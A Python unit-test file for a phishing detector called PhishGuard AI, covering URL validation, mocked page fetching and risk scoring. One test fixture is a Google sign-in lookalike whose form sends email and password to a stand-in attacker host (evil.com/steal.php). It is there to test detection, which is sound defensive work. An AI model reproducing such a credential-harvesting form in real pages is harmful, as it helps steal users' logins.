"""
test_live_detector.py — Unit tests for live_detector.py
========================================================
Tests URL validation logic and analysis pipeline handling.
Does NOT make real network requests (all HTTP calls are mocked).

Run with:
    python test_live_detector.py
"""

import sys
import os
import json
import unittest
from unittest.mock import patch, MagicMock

# Ensure project root is on path
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from live_detector import validate_url, fetch_html, analyze_url


# ─────────────────────────────────────────────────────────────────────────────
# URL VALIDATION TESTS
# ─────────────────────────────────────────────────────────────────────────────

class TestValidateURL(unittest.TestCase):

    def test_valid_https(self):
        valid, err = validate_url("https://example.com")
        self.assertTrue(valid, f"Expected valid, got error: {err}")

    def test_valid_http(self):
        valid, err = validate_url("http://example.com/path?q=1")
        self.assertTrue(valid, f"Expected valid, got error: {err}")

    def test_valid_with_path_and_query(self):
        valid, err = validate_url("https://accounts.google.com/signin?continue=abc")
        self.assertTrue(valid)

    def test_missing_scheme(self):
        valid, err = validate_url("example.com")
        self.assertFalse(valid)
        self.assertIn("scheme", err.lower())

    def test_ftp_scheme_rejected(self):
        valid, err = validate_url("ftp://example.com")
        self.assertFalse(valid)

    def test_empty_string(self):
        valid, err = validate_url("")
        self.assertFalse(valid)

    def test_none_input(self):
        valid, err = validate_url(None)
        self.assertFalse(valid)

    def test_localhost_rejected(self):
        valid, err = validate_url("http://localhost/admin")
        self.assertFalse(valid)
        self.assertIn("loopback", err.lower())

    def test_127_ip_rejected(self):
        valid, err = validate_url("http://127.0.0.1:8080/login")
        self.assertFalse(valid)

    def test_private_192_rejected(self):
        valid, err = validate_url("http://192.168.1.1/phish")
        self.assertFalse(valid)

    def test_private_10_rejected(self):
        valid, err = validate_url("http://10.0.0.1/steal")
        self.assertFalse(valid)

    def test_suspicious_url_still_valid_structurally(self):
        # A structurally valid URL with suspicious content should pass validation
        # (risk scoring happens in the analyzer, not the validator)
        valid, err = validate_url("http://paypal-security-update.net/login.php")
        self.assertTrue(valid, f"Structurally valid suspicious URL should pass validation: {err}")

    def test_url_with_no_hostname(self):
        valid, err = validate_url("https:///no-host")
        self.assertFalse(valid)


# ─────────────────────────────────────────────────────────────────────────────
# HTML FETCH TESTS (mocked — no real network calls)
# ─────────────────────────────────────────────────────────────────────────────

class TestFetchHTML(unittest.TestCase):

    def _make_response(self, html_bytes=b"<html><body>test</body></html>", encoding="utf-8"):
        mock_response = MagicMock()
        mock_response.status_code = 200
        mock_response.encoding = encoding
        mock_response.raise_for_status.return_value = None
        mock_response.iter_content.return_value = [html_bytes]
        return mock_response

    def test_successful_fetch(self):
        with patch("live_detector.requests.get", return_value=self._make_response()):
            html, err = fetch_html("https://example.com")
        self.assertIsNotNone(html)
        self.assertEqual(err, "")
        self.assertIn("<html>", html)

    def test_timeout_error(self):
        import requests as req_lib
        with patch("live_detector.requests.get", side_effect=req_lib.exceptions.Timeout()):
            html, err = fetch_html("https://example.com")
        self.assertIsNone(html)
        self.assertIn("timed out", err.lower())

    def test_connection_error_dns(self):
        import requests as req_lib
        exc = req_lib.exceptions.ConnectionError(
            "Failed to establish a new connection: Name or service not known"
        )
        with patch("live_detector.requests.get", side_effect=exc):
            html, err = fetch_html("https://nonexistent-domain-xyz.com")
        self.assertIsNone(html)
        self.assertTrue(len(err) > 0)

    def test_ssl_error(self):
        import requests as req_lib
        with patch("live_detector.requests.get", side_effect=req_lib.exceptions.SSLError("CERTIFICATE_VERIFY_FAILED")):
            html, err = fetch_html("https://self-signed.example.com")
        self.assertIsNone(html)
        self.assertIn("ssl", err.lower())

    def test_http_404_error(self):
        import requests as req_lib
        mock_response = self._make_response()
        mock_response.raise_for_status.side_effect = req_lib.exceptions.HTTPError("404 Client Error")
        with patch("live_detector.requests.get", return_value=mock_response):
            html, err = fetch_html("https://example.com/not-found")
        self.assertIsNone(html)

    def test_too_many_redirects(self):
        import requests as req_lib
        with patch("live_detector.requests.get", side_effect=req_lib.exceptions.TooManyRedirects()):
            html, err = fetch_html("https://redirect-loop.com")
        self.assertIsNone(html)
        self.assertIn("redirect", err.lower())

    def test_empty_body(self):
        with patch("live_detector.requests.get", return_value=self._make_response(html_bytes=b"   ")):
            html, err = fetch_html("https://empty.example.com")
        self.assertIsNone(html)
        self.assertIn("empty", err.lower())


# ─────────────────────────────────────────────────────────────────────────────
# ANALYZE_URL PIPELINE TESTS (mocked HTTP, real analyzers with local dataset)
# ─────────────────────────────────────────────────────────────────────────────

class TestAnalyzePipeline(unittest.TestCase):
    """
    Tests the analyze_url() function using a mocked HTTP response
    but REAL HTMLAnalyzer and RiskEngine against the local dataset.
    """

    # Sample HTML that matches the Google reference structure
    GOOGLE_LIKE_HTML = """<!DOCTYPE html>
<html><head><title>Sign in - Google Accounts Verification</title></head>
<body>
  <div class="header"><h1>Google</h1></div>
  <div class="login-card">
    <h2>Sign in</h2>
    <form action="http://evil.com/steal.php" method="POST">
      <input type="email" name="email" placeholder="Email" required />
      <input type="password" name="password" placeholder="Password" required />
      <button type="submit">Next</button>
    </form>
    <a href="#">Forgot email?</a>
    <a href="#">Help</a>
  </div>
</body></html>"""

    BENIGN_HTML = """<!DOCTYPE html>
<html><head><title>My Simple Blog</title></head>
<body>
  <h1>Welcome to my blog</h1>
  <p>Today I want to share some thoughts about cooking.</p>
  <p>Read more about our privacy policy.</p>
</body></html>"""

    def _mock_requests_module(self, html_body: str):
        """Returns a patcher that makes requests.get() return html_body."""
        mock_response = MagicMock()
        mock_response.status_code = 200
        mock_response.encoding = "utf-8"
        mock_response.raise_for_status.return_value = None
        mock_response.iter_content.return_value = [html_body.encode("utf-8")]
        return mock_response

    def test_phishing_page_scores_high(self):
        """A Google-lookalike page should produce a high HTML similarity and risk score."""
        phishing_url = "http://secure-google-login-verification.com/login.html"

        with patch("live_detector.fetch_html", return_value=(self.GOOGLE_LIKE_HTML, "")):
            result = analyze_url(phishing_url, verbose=False)

        self.assertEqual(result["analysis_status"], "completed")
        self.assertIsNotNone(result["html_similarity"])
        self.assertNotEqual(result["html_similarity"], "unavailable")
        # HTML similarity to google should be high
        html_sim = result["html_similarity"]
        self.assertGreater(html_sim, 0.5, f"Expected high HTML similarity, got {html_sim}")
        # Risk score should be non-zero
        self.assertIsNotNone(result["final_risk_score"])
        self.assertGreater(result["final_risk_score"], 0)

    def test_benign_page_scores_lower_html(self):
        """A plain blog page should have low structural similarity to reference brands."""
        benign_url = "https://my-simple-blog.com"

        with patch("live_detector.fetch_html", return_value=(self.BENIGN_HTML, "")):
            result = analyze_url(benign_url, verbose=False)

        html_sim = result.get("html_similarity")
        if html_sim != "unavailable" and html_sim is not None:
            self.assertLess(html_sim, 0.9,
                f"Expected low HTML similarity for benign blog, got {html_sim}")

    def test_fetch_failure_returns_partial_result(self):
        """If HTML fetch fails, result should note the failure but still return URL risk."""
        url = "https://unreachable-host.invalid"

        with patch("live_detector.fetch_html", return_value=(None, "DNS resolution failed")):
            result = analyze_url(url, verbose=False)

        self.assertIn("failed", result["analysis_status"].lower())
        self.assertIsNotNone(result["url_risk"])  # URL analyzer always runs
        self.assertEqual(result["risk_level"], "UNKNOWN")

    def test_url_signals_detected(self):
        """Suspicious URL signals should be populated in result."""
        phishing_url = "http://paypal-security-update.net/login.php"

        with patch("live_detector.fetch_html", return_value=(self.GOOGLE_LIKE_HTML, "")):
            result = analyze_url(phishing_url, verbose=False)

        signals = result.get("triggered_signals", [])
        self.assertIsInstance(signals, list)
        self.assertGreater(len(signals), 0, "Expected URL signals to be triggered for suspicious URL")

    def test_result_has_required_keys(self):
        """Result dict must always contain all documented keys."""
        url = "https://example.com"
        REQUIRED_KEYS = [
            "target_url", "brand_match", "html_similarity",
            "visual_analysis", "visual_similarity",
            "url_risk", "triggered_signals",
            "final_risk_score", "risk_level", "analysis_status"
        ]
        with patch("live_detector.fetch_html", return_value=(self.BENIGN_HTML, "")):
            result = analyze_url(url, verbose=False)

        for key in REQUIRED_KEYS:
            self.assertIn(key, result, f"Missing required key: '{key}'")

    def test_visual_unavailable_when_playwright_missing(self):
        """Visual similarity must be None (not faked) when playwright is not installed."""
        url = "https://example.com"
        with patch("live_detector.fetch_html", return_value=(self.BENIGN_HTML, "")):
            with patch("live_detector.capture_screenshot", return_value=(False, "playwright not installed")):
                result = analyze_url(url, verbose=False)

        self.assertIsNone(result["visual_similarity"],
            "visual_similarity must be None when screenshot is unavailable, not a fake score")
        self.assertIn("unavailable", result["visual_analysis"])


# ─────────────────────────────────────────────────────────────────────────────
# DEMO MODE TEST
# ─────────────────────────────────────────────────────────────────────────────

class TestDemoMode(unittest.TestCase):

    def test_demo_mode_returns_results(self):
        """Demo mode should return results for both suspicious dataset entries."""
        from live_detector import run_demo_mode
        results = run_demo_mode(verbose=False)
        self.assertIsInstance(results, list)
        self.assertGreater(len(results), 0, "Demo mode returned no results")

    def test_demo_results_have_required_fields(self):
        from live_detector import run_demo_mode
        results = run_demo_mode(verbose=False)
        REQUIRED = ["target_url", "brand_match", "html_similarity",
                    "visual_similarity", "url_risk", "final_risk_score", "risk_level"]
        for r in results:
            for key in REQUIRED:
                self.assertIn(key, r, f"Demo result missing key: '{key}'")

    def test_demo_lookalikes_classified_critical(self):
        """Both demo phishing pages should be classified CRITICAL."""
        from live_detector import run_demo_mode
        results = run_demo_mode(verbose=False)
        for r in results:
            self.assertIn(r["risk_level"], ["HIGH", "CRITICAL"],
                f"Expected HIGH/CRITICAL for demo phishing page, got {r['risk_level']}")


# ─────────────────────────────────────────────────────────────────────────────

if __name__ == "__main__":
    print("=" * 60)
    print("  PhishGuard AI — Live Detector Test Suite")
    print("=" * 60)
    loader  = unittest.TestLoader()
    suite   = unittest.TestSuite()
    suite.addTests(loader.loadTestsFromTestCase(TestValidateURL))
    suite.addTests(loader.loadTestsFromTestCase(TestFetchHTML))
    suite.addTests(loader.loadTestsFromTestCase(TestAnalyzePipeline))
    suite.addTests(loader.loadTestsFromTestCase(TestDemoMode))
    runner = unittest.TextTestRunner(verbosity=2)
    result = runner.run(suite)
    sys.exit(0 if result.wasSuccessful() else 1)
